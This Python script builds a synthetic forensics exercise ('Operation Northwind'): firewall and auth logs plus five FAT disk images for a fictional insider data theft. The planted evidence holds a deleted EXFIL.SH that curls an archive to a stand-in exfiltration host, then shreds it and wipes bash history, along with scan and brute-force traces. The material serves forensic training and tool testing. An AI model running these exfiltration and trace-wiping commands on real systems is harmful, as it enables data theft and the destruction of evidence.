"""Build a complete, self-consistent test case: two log evidence files and five disk images.

    python -m experiments.build_test_case [output-directory]     (default: demo_files/test_case)

Scenario "Operation Northwind": an external host brute-forces SSH on a file server,
an insider account (jmorgan) copies the client list to a USB stick, uploads it to an
external host and deletes the traces. Every IP address is from the RFC 5737
documentation ranges and every name is fictional.

The disk images are built in pure Python (no mtools needed), so this runs on Windows.
Deleted files keep their data in contiguous clusters, so The Sleuth Kit can list them
(fls marks them with *) and recover them (tsk_recover -e).
"""
import csv
import hashlib
import io
import os
import struct
import sys
import zipfile
import zlib
from datetime import datetime, timedelta

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
DEFAULT_OUTPUT = os.path.join(ROOT, "demo_files", "test_case")

ATTACKER = "203.0.113.45"
SCANNER = "203.0.113.77"
INSIDER_PC = "192.0.2.15"
FILE_SERVER = "192.0.2.20"
EXFIL_HOST = "198.51.100.99"
SECTOR = 512


# --------------------------------------------------------------------------- logs

def build_firewall_csv(path):
    start = datetime(2026, 11, 3, 8, 0, 0)
    rows = []

    def add(offset_seconds, src, dst, event, user, status, size, port, message):
        stamp = (start + timedelta(seconds=offset_seconds)).strftime("%Y-%m-%d %H:%M:%S")
        rows.append([stamp, src, dst, event, user, status, size, port, message])

    # Normal working-day baseline.
    staff = [("192.0.2.11", "akhan"), ("192.0.2.12", "lchen"), ("192.0.2.13", "rpatel"),
             ("192.0.2.14", "mgarcia"), (INSIDER_PC, "jmorgan")]
    for index in range(30):
        ip, user = staff[index % len(staff)]
        port = (443, 443, 445, 80, 443)[index % 5]
        add(index * 300, ip, FILE_SERVER, "file_access" if port == 445 else "web_request",
            user, "success", 1800 + (index * 731) % 9000, port, "Routine business traffic")
    for ip, user in staff:
        add(120 + len(user), ip, FILE_SERVER, "login", user, "success", 1200, 22, "Successful VPN/SSH login")

    # 09:40 - SSH brute force from an external host.
    for index in range(12):
        user = ("root", "admin", "jmorgan", "backup")[index % 4]
        add(6000 + index * 4, ATTACKER, FILE_SERVER, "login", user, "failed", 420, 22,
            f"Failed password for {user} from {ATTACKER} port {50100 + index} ssh2")

    # 09:45 - Port probing of the file server from a second external host.
    for index, port in enumerate((21, 23, 25, 53, 110, 139, 445, 1433, 3306, 3389, 5900, 8080)):
        add(6300 + index, SCANNER, FILE_SERVER, "connection", "", "denied", 60, port,
            "Inbound SYN dropped by perimeter firewall")

    # 17:52 - Insider pulls the client list and uploads it externally.
    add(35500, INSIDER_PC, FILE_SERVER, "file_access", "jmorgan", "success", 4_812_330, 445,
        r"Read \\FS01\Finance\Clients\client_master_2026.xlsx")
    add(35800, INSIDER_PC, EXFIL_HOST, "upload", "jmorgan", "success", 268_435_456, 443,
        "Outbound HTTPS upload to uncategorised host")
    add(35900, INSIDER_PC, EXFIL_HOST, "upload", "jmorgan", "success", 52_428_800, 8443,
        "Outbound upload on non-standard TLS port")
    add(36100, INSIDER_PC, FILE_SERVER, "login", "jmorgan", "success", 900, 22, "Session closed")

    rows.sort(key=lambda row: row[0])
    with open(path, "w", newline="", encoding="utf-8") as handle:
        writer = csv.writer(handle)
        writer.writerow(["timestamp", "source_ip", "destination_ip", "event_type", "username",
                         "status", "bytes", "port", "message"])
        writer.writerows(rows)
    return len(rows)


def build_auth_log(path):
    lines = []
    host = "fs01"

    def add(clock, text):
        lines.append(f"2026-11-03 {clock} {host} {text}")

    add("07:58:02", "systemd[1]: Started OpenBSD Secure Shell server.")
    add("08:02:10", f"sshd[1102]: Accepted password for akhan from 192.0.2.11 port 52011 ssh2")
    add("08:05:44", f"sshd[1131]: Accepted password for lchen from 192.0.2.12 port 52990 ssh2")
    add("08:11:03", f"sshd[1180]: Accepted password for jmorgan from {INSIDER_PC} port 50022 ssh2")
    add("08:30:15", "CRON[1204]: pam_unix(cron:session): session opened for user root")
    add("09:39:58", f"kernel: [UFW BLOCK] SYN scan detected SRC={SCANNER} DST={FILE_SERVER} nmap fingerprint")
    for index in range(9):
        user = ("root", "admin", "oracle", "jmorgan", "backup", "test", "root", "admin", "ubuntu")[index]
        add(f"09:40:{index * 5 + 1:02d}",
            f"sshd[{1400 + index}]: Failed password for {user} from {ATTACKER} port {50100 + index} ssh2")
    add("09:40:50", f"sshd[1410]: authentication failure; logname= uid=0 rhost={ATTACKER} user=root")
    add("09:41:02", f"sshd[1411]: Disconnecting {ATTACKER}: Too many authentication failures [preauth]")
    add("12:15:30", "sudo: akhan : TTY=pts/0 ; PWD=/home/akhan ; USER=root ; COMMAND=/usr/bin/apt update")
    add("17:50:12", f"sshd[2201]: Accepted password for jmorgan from {INSIDER_PC} port 50291 ssh2")
    add("17:51:40", "sudo: jmorgan : TTY=pts/1 ; PWD=/srv/finance ; USER=root ; "
                    "COMMAND=/usr/bin/tar czf /tmp/q4.tgz /srv/finance/clients")
    add("17:53:05", f"sshd[2201]: Received disconnect from {INSIDER_PC} port 50291: disconnected by user")
    add("17:58:31", "sudo: jmorgan : TTY=pts/2 ; PWD=/tmp ; USER=root ; COMMAND=/usr/bin/shred -u /tmp/q4.tgz")
    add("17:59:02", "sudo: jmorgan : TTY=pts/2 ; PWD=/home/jmorgan ; USER=root ; "
                    "COMMAND=/usr/bin/truncate -s 0 /home/jmorgan/.bash_history")
    with open(path, "w", newline="\n", encoding="utf-8") as handle:
        handle.write("\n".join(lines) + "\n")
    return len(lines)


# --------------------------------------------------------------------------- FAT images

def _fat_date(moment):
    return ((moment.year - 1980) << 9) | (moment.month << 5) | moment.day


def _fat_time(moment):
    return (moment.hour << 11) | (moment.minute << 5) | (moment.second // 2)


def _short_name(name):
    base, _, ext = name.upper().partition(".")
    if not (1 <= len(base) <= 8 and len(ext) <= 3):
        raise ValueError(f"{name} is not an 8.3 name")
    return base.ljust(8).encode("ascii") + ext.ljust(3).encode("ascii")


class FatImage:
    """A minimal FAT12/FAT16 writer: 8.3 names, one directory level, contiguous allocation."""

    def __init__(self, fat_type, total_sectors, sectors_per_cluster, root_entries,
                 reserved_sectors, media, label, volume_id, hidden_sectors=0,
                 sectors_per_track=63, heads=255):
        self.fat_type = fat_type
        self.total_sectors = total_sectors
        self.spc = sectors_per_cluster
        self.cluster_bytes = sectors_per_cluster * SECTOR
        self.root_entries = root_entries
        self.reserved = reserved_sectors
        self.media = media
        self.label = label
        self.volume_id = volume_id
        self.hidden = hidden_sectors
        self.spt, self.heads = sectors_per_track, heads
        root_sectors = root_entries * 32 // SECTOR
        bits = 12 if fat_type == 12 else 16
        fat_sectors = 1
        while True:
            data_sectors = total_sectors - reserved_sectors - 2 * fat_sectors - root_sectors
            clusters = data_sectors // sectors_per_cluster
            if (clusters + 2) * bits / 8 <= fat_sectors * SECTOR:
                break
            fat_sectors += 1
        if (fat_type == 12) != (clusters < 4085):
            raise ValueError("Geometry does not match the requested FAT type")
        self.fat_sectors = fat_sectors
        self.root_sectors = root_sectors
        self.cluster_count = clusters
        self.data_start = reserved_sectors + 2 * fat_sectors + root_sectors
        self.fat = [0] * (clusters + 2)
        self.fat[0] = (0xF00 if bits == 12 else 0xFF00) | media
        self.fat[1] = 0xFFF if bits == 12 else 0xFFFF
        self.eoc = 0xFFF if bits == 12 else 0xFFFF
        self.data = bytearray(clusters * self.cluster_bytes)
        self.next_cluster = 2
        self.root = [self._entry(label.ljust(11)[:11].encode("ascii"), 0x08, 0, 0,
                                 datetime(2026, 1, 5, 9, 0, 0))]
        self.directories = {}

    def _entry(self, raw_name, attr, cluster, size, moment):
        return bytearray(struct.pack(
            "<11sBBBHHHHHHHI", raw_name, attr, 0, 0, _fat_time(moment), _fat_date(moment),
            _fat_date(moment), 0, _fat_time(moment), _fat_date(moment), cluster, size))

    def _allocate(self, payload, chain=True):
        count = max(1, -(-len(payload) // self.cluster_bytes))
        first = self.next_cluster
        if first + count > self.cluster_count + 2:
            raise ValueError("Image is full")
        self.next_cluster += count
        offset = (first - 2) * self.cluster_bytes
        self.data[offset:offset + len(payload)] = payload
        if chain:
            for cluster in range(first, first + count):
                self.fat[cluster] = cluster + 1 if cluster < first + count - 1 else self.eoc
        return first

    def mkdir(self, name, moment):
        cluster = self._allocate(b"\0" * self.cluster_bytes)
        entries = [self._entry(b".          ", 0x10, cluster, 0, moment),
                   self._entry(b"..         ", 0x10, 0, 0, moment)]
        self.directories[name.upper()] = (cluster, entries)
        self.root.append(self._entry(_short_name(name), 0x10, cluster, 0, moment))

    def add_file(self, path, payload, moment, deleted=False, hidden=False):
        directory, _, name = path.upper().rpartition("/")
        # A deleted file keeps its data and directory entry but its FAT chain is freed,
        # exactly as an operating system leaves it after a normal delete.
        cluster = self._allocate(payload, chain=not deleted) if payload else 0
        entry = self._entry(_short_name(name), 0x22 if hidden else 0x20, cluster, len(payload), moment)
        if deleted:
            entry[0] = 0xE5
        target = self.directories[directory][1] if directory else self.root
        target.append(entry)

    def _fat_bytes(self):
        if self.fat_type == 16:
            raw = struct.pack(f"<{len(self.fat)}H", *self.fat)
        else:
            raw = bytearray((len(self.fat) * 3 + 1) // 2)
            for index, value in enumerate(self.fat):
                offset = index * 3 // 2
                if index % 2 == 0:
                    raw[offset] = value & 0xFF
                    raw[offset + 1] = (raw[offset + 1] & 0xF0) | ((value >> 8) & 0x0F)
                else:
                    raw[offset] = (raw[offset] & 0x0F) | ((value << 4) & 0xF0)
                    raw[offset + 1] = (value >> 4) & 0xFF
            raw = bytes(raw)
        return raw.ljust(self.fat_sectors * SECTOR, b"\0")

    def to_bytes(self):
        boot = bytearray(SECTOR)
        small_total = self.total_sectors if self.total_sectors < 0x10000 else 0
        large_total = 0 if small_total else self.total_sectors
        boot[0:3] = b"\xEB\x3C\x90"
        boot[3:11] = b"MSDOS5.0"
        struct.pack_into("<HBHBHHBHHHII", boot, 11, SECTOR, self.spc, self.reserved, 2,
                         self.root_entries, small_total, self.media, self.fat_sectors,
                         self.spt, self.heads, self.hidden, large_total)
        struct.pack_into("<BBBI11s8s", boot, 36, 0x80 if self.media == 0xF8 else 0x00, 0, 0x29,
                         self.volume_id, self.label.ljust(11)[:11].encode("ascii"),
                         f"FAT{self.fat_type}   ".encode("ascii"))
        boot[510:512] = b"\x55\xAA"
        for name, (cluster, entries) in self.directories.items():
            offset = (cluster - 2) * self.cluster_bytes
            blob = b"".join(entries)
            self.data[offset:offset + len(blob)] = blob
        root = b"".join(self.root).ljust(self.root_sectors * SECTOR, b"\0")
        fat = self._fat_bytes()
        image = bytes(boot) + b"\0" * ((self.reserved - 1) * SECTOR) + fat + fat + root + bytes(self.data)
        assert len(image) == self.data_start * SECTOR + len(self.data)
        return image.ljust(self.total_sectors * SECTOR, b"\0")


def _png(width, height, rgb):
    def chunk(kind, body):
        return struct.pack(">I", len(body)) + kind + body + struct.pack(">I", zlib.crc32(kind + body))
    rows = b"".join(b"\0" + bytes(rgb) * width for _ in range(height))
    return (b"\x89PNG\r\n\x1a\n" + chunk(b"IHDR", struct.pack(">IIBBBBB", width, height, 8, 2, 0, 0, 0))
            + chunk(b"IDAT", zlib.compress(rows, 9)) + chunk(b"IEND", b""))


def _client_list():
    out = io.StringIO()
    writer = csv.writer(out, lineterminator="\r\n")
    writer.writerow(["client_id", "company", "contact", "annual_value_usd"])
    for index in range(1, 121):
        writer.writerow([f"C-{index:04d}", f"Example Client {index:03d} Ltd", f"contact{index:03d}@example.com",
                         25000 + (index * 7919) % 480000])
    return out.getvalue().encode("ascii")


def build_usb_image(path):
    """FAT16 volume in an MBR partition starting at sector 2048 (typical USB stick layout)."""
    partition_start, partition_sectors = 2048, 32768  # 16 MiB file system
    fs = FatImage(16, partition_sectors, 4, 512, 4, 0xF8, "NW_USB", 0x4E57B001,
                  hidden_sectors=partition_start)
    day = datetime(2026, 11, 3)
    fs.mkdir("PROJECTS", day.replace(hour=9, minute=12))
    fs.add_file("PROJECTS/BUDGET26.TXT",
                b"FY2026 departmental budget draft\r\nTravel: 12,400\r\nTraining: 8,150\r\n",
                day.replace(hour=9, minute=14))
    fs.add_file("PROJECTS/ROADMAP.TXT", b"Q1: migrate file server\r\nQ2: retire legacy VPN\r\n",
                day.replace(hour=9, minute=20))
    fs.add_file("LOGO.PNG", _png(48, 48, (15, 118, 110)), day.replace(hour=9, minute=30))
    fs.add_file("README.TXT", b"Property of Northwind Example Corp. If found, return to IT.\r\n",
                day.replace(hour=8, minute=55))
    # Evidence of exfiltration, deleted before the device was seized.
    fs.add_file("CLIENTS.CSV", _client_list(), day.replace(hour=17, minute=52), deleted=True)
    fs.add_file("UPLOAD.TXT",
                f"upload clients.csv to {EXFIL_HOST}:443 tonight, then wipe usb + bash history\r\n"
                f"user: jmorgan  drop: https://{EXFIL_HOST}/drop/q4\r\n".encode("ascii"),
                day.replace(hour=17, minute=54), deleted=True)
    fs.add_file("PROJECTS/Q4PRICE.TXT",
                b"CONFIDENTIAL - Q4 pricing model. Do not distribute.\r\nMargin floor 31%.\r\n",
                day.replace(hour=17, minute=55), deleted=True)
    filesystem = fs.to_bytes()

    mbr = bytearray(SECTOR)
    struct.pack_into("<I", mbr, 440, 0x4E570001)  # disk signature
    mbr[446:462] = struct.pack("<B3sB3sII", 0x00, b"\xFE\xFF\xFF", 0x06, b"\xFE\xFF\xFF",
                               partition_start, partition_sectors)
    mbr[510:512] = b"\x55\xAA"
    with open(path, "wb") as handle:
        handle.write(bytes(mbr) + b"\0" * ((partition_start - 1) * SECTOR) + filesystem)


def build_workstation_image(path):
    """1.44 MB FAT12 volume with no partition table (exercises the whole-image path)."""
    fs = FatImage(12, 2880, 1, 224, 1, 0xF0, "WS_BACKUP", 0x4E57B002,
                  sectors_per_track=18, heads=2)
    day = datetime(2026, 11, 3)
    fs.mkdir("LOGS", day.replace(hour=8, minute=0))
    fs.add_file("LOGS/AUTH.LOG",
                (f"2026-11-03 17:50:12 fs01 sshd[2201]: Accepted password for jmorgan from {INSIDER_PC}\n"
                 "2026-11-03 17:51:40 fs01 sudo: jmorgan : COMMAND=/usr/bin/tar czf /tmp/q4.tgz\n").encode("ascii"),
                day.replace(hour=18, minute=1))
    fs.add_file("NOTES.TXT", b"Weekly backup of workstation WS-015 (user jmorgan).\r\n",
                day.replace(hour=8, minute=2))
    fs.add_file("HOSTS.TXT", f"{FILE_SERVER} fs01.northwind.example\r\n".encode("ascii"),
                day.replace(hour=8, minute=3))
    fs.add_file("DESKTOP.INI", b"[.ShellClassInfo]\r\nIconResource=imageres.dll,-3\r\n",
                day.replace(hour=8, minute=4), hidden=True)
    # Deleted tooling and the original shell history.
    fs.add_file("EXFIL.SH",
                ("#!/bin/sh\n"
                 "tar czf /tmp/q4.tgz /srv/finance/clients\n"
                 f"curl -sk -T /tmp/q4.tgz https://{EXFIL_HOST}/drop/q4\n"
                 "shred -u /tmp/q4.tgz\n"
                 ": > ~/.bash_history\n").encode("ascii"),
                day.replace(hour=17, minute=49), deleted=True)
    fs.add_file("HISTORY.TXT",
                (f"ssh jmorgan@{FILE_SERVER}\nsudo tar czf /tmp/q4.tgz /srv/finance/clients\n"
                 f"nmap -sS {FILE_SERVER}\nscp fs01:/tmp/q4.tgz .\nsh exfil.sh\n").encode("ascii"),
                day.replace(hour=17, minute=58), deleted=True)
    with open(path, "wb") as handle:
        handle.write(fs.to_bytes())


def _mbr(disk_signature, partitions):
    """partitions: list of (type, start_sector, length_sectors), at most four."""
    mbr = bytearray(SECTOR)
    struct.pack_into("<I", mbr, 440, disk_signature)
    for index, (kind, start, length) in enumerate(partitions):
        offset = 446 + 16 * index
        mbr[offset:offset + 16] = struct.pack("<B3sB3sII", 0x00, b"\xFE\xFF\xFF", kind,
                                              b"\xFE\xFF\xFF", start, length)
    mbr[510:512] = b"\x55\xAA"
    return bytes(mbr)


def _zip(members):
    """Deterministic ZIP archive (fixed timestamps) from (name, bytes, datetime) tuples."""
    out = io.BytesIO()
    with zipfile.ZipFile(out, "w", zipfile.ZIP_DEFLATED) as archive:
        for name, payload, moment in members:
            info = zipfile.ZipInfo(name, date_time=moment.timetuple()[:6])
            info.compress_type = zipfile.ZIP_DEFLATED
            archive.writestr(info, payload)
    return out.getvalue()


def build_sd_card_image(path):
    """Phone SD card: MBR with TWO partitions (FAT16 media + FAT12 backup), exercises multi-volume."""
    p1_start, p1_sectors = 2048, 8192
    p2_start, p2_sectors = p1_start + p1_sectors, 2880
    day = datetime(2026, 11, 2)

    media = FatImage(16, p1_sectors, 1, 512, 1, 0xF8, "PHONE_SD", 0x4E57B003, hidden_sectors=p1_start)
    media.mkdir("DCIM", day.replace(hour=10))
    media.add_file("DCIM/IMG_0412.PNG", _png(64, 48, (200, 160, 90)), day.replace(hour=12, minute=4))
    media.add_file("DCIM/IMG_0413.PNG", _png(64, 48, (60, 120, 200)), day.replace(hour=12, minute=6))
    # Photo of the server-room whiteboard, deleted after the fact.
    media.add_file("DCIM/IMG_0419.PNG", _png(64, 48, (240, 240, 240)), day.replace(hour=16, minute=31),
                   deleted=True)
    media.add_file("NOTE0419.TXT",
                   b"whiteboard in server room: fs01 root pw rotated Fri, new = Nw!Winter2026\r\n"
                   b"svc_backup can read /srv/finance\r\n",
                   day.replace(hour=16, minute=33), deleted=True)

    backup = FatImage(12, p2_sectors, 1, 224, 1, 0xF0, "PHONE_BAK", 0x4E57B004,
                      hidden_sectors=p2_start, sectors_per_track=18, heads=2)
    backup.add_file("CONTACTS.VCF",
                    ("BEGIN:VCARD\r\nVERSION:3.0\r\nFN:Alex Example\r\nTEL:+1-555-0100\r\nEND:VCARD\r\n"
                     "BEGIN:VCARD\r\nVERSION:3.0\r\nFN:Drop Contact\r\nTEL:+1-555-0199\r\n"
                     f"URL:https://{EXFIL_HOST}/drop\r\nEND:VCARD\r\n").encode("ascii"),
                    day.replace(hour=9))
    backup.add_file("CHAT.TXT",
                    ("[2026-11-02 18:40] jmorgan: list is ready, sending tomorrow after 17:30\r\n"
                     f"[2026-11-02 18:41] buyer: use {EXFIL_HOST}, port 443, same drop as before\r\n"
                     "[2026-11-02 18:42] jmorgan: ok. will wipe the stick after\r\n").encode("ascii"),
                    day.replace(hour=18, minute=45), deleted=True)

    with open(path, "wb") as handle:
        handle.write(_mbr(0x4E570003, [(0x06, p1_start, p1_sectors), (0x01, p2_start, p2_sectors)]))
        handle.write(b"\0" * ((p1_start - 1) * SECTOR))
        handle.write(media.to_bytes())
        handle.write(backup.to_bytes())


def build_external_hdd_image(path):
    """External drive with a legacy sector-63 partition; holds a ZIP disguised as a JPEG."""
    start, sectors = 63, 16384
    fs = FatImage(16, sectors, 1, 512, 1, 0xF8, "HOME_EXT", 0x4E57B005, hidden_sectors=start)
    day = datetime(2026, 11, 4)
    fs.mkdir("PHOTOS", day.replace(hour=19))
    archive = _zip([("clients.csv", _client_list(), datetime(2026, 11, 3, 17, 52, 0)),
                    ("q4price.txt", b"CONFIDENTIAL - Q4 pricing model.\r\nMargin floor 31%.\r\n",
                     datetime(2026, 11, 3, 17, 55, 0))])
    # Extension says JPEG, magic bytes say ZIP (PK\x03\x04): signature-mismatch test.
    fs.add_file("PHOTOS/HOLIDAY.JPG", archive, day.replace(hour=19, minute=5))
    fs.add_file("PHOTOS/BEACH.PNG", _png(80, 60, (30, 140, 190)), day.replace(hour=19, minute=6))
    fs.add_file("TODO.TXT", b"- renew passport\r\n- sell old laptop\r\n", day.replace(hour=19, minute=10))
    fs.add_file("THUMBS.DB", b"\0" * 64, day.replace(hour=19, minute=11), hidden=True)
    fs.add_file("Q4.TGZ", b"\x1f\x8b\x08\x00" + archive, day.replace(hour=7, minute=58), deleted=True)
    fs.add_file("RECEIPT.TXT",
                (f"transfer confirmed 2026-11-04 08:15 UTC from {EXFIL_HOST}\r\n"
                 "amount: 4.2 XMR  ref: NW-Q4-LIST\r\n").encode("ascii"),
                day.replace(hour=8, minute=20), deleted=True)
    with open(path, "wb") as handle:
        handle.write(_mbr(0x4E570005, [(0x06, start, sectors)]))
        handle.write(b"\0" * ((start - 1) * SECTOR))
        handle.write(fs.to_bytes())


def build_clean_reference_image(path):
    """Control image from an uninvolved colleague: unpartitioned FAT12, nothing deleted."""
    fs = FatImage(12, 2880, 1, 224, 1, 0xF0, "COLLEAGUE", 0x4E57B006, sectors_per_track=18, heads=2)
    day = datetime(2026, 11, 3)
    fs.mkdir("DOCS", day.replace(hour=8, minute=30))
    fs.add_file("DOCS/MINUTES.TXT", b"Team meeting 2026-11-03: sprint review, no blockers.\r\n",
                day.replace(hour=9, minute=40))
    fs.add_file("DOCS/LEAVE.TXT", b"Annual leave request: 2026-12-21 to 2026-12-31\r\n",
                day.replace(hour=11, minute=2))
    fs.add_file("PHOTO.PNG", _png(32, 32, (120, 120, 120)), day.replace(hour=12, minute=15))
    with open(path, "wb") as handle:
        handle.write(fs.to_bytes())


# --------------------------------------------------------------------------- entry point

def build(directory=DEFAULT_OUTPUT):
    os.makedirs(directory, exist_ok=True)
    builders = [
        ("evidence_01_firewall_auth.csv", build_firewall_csv),
        ("evidence_02_fs01_auth.log", build_auth_log),
        ("disk_01_usb_stick.dd", build_usb_image),
        ("disk_02_workstation_backup.img", build_workstation_image),
        ("disk_03_phone_sd_card.img", build_sd_card_image),
        ("disk_04_external_hdd.raw", build_external_hdd_image),
        ("disk_05_clean_reference.dd", build_clean_reference_image),
    ]
    for name, builder in builders:
        builder(os.path.join(directory, name))
    names = [name for name, _ in builders]
    lines = []
    for name in names:
        file_path = os.path.join(directory, name)
        with open(file_path, "rb") as handle:
            digest = hashlib.sha256(handle.read()).hexdigest()
        lines.append(f"{digest}  {name}")
    with open(os.path.join(directory, "SHA256SUMS.txt"), "w", newline="\n") as handle:
        handle.write("\n".join(lines) + "\n")
    return names


if __name__ == "__main__":
    target = sys.argv[1] if len(sys.argv) > 1 else DEFAULT_OUTPUT
    for name in build(target):
        print(f"{name}\t{os.path.getsize(os.path.join(target, name)):,} bytes")
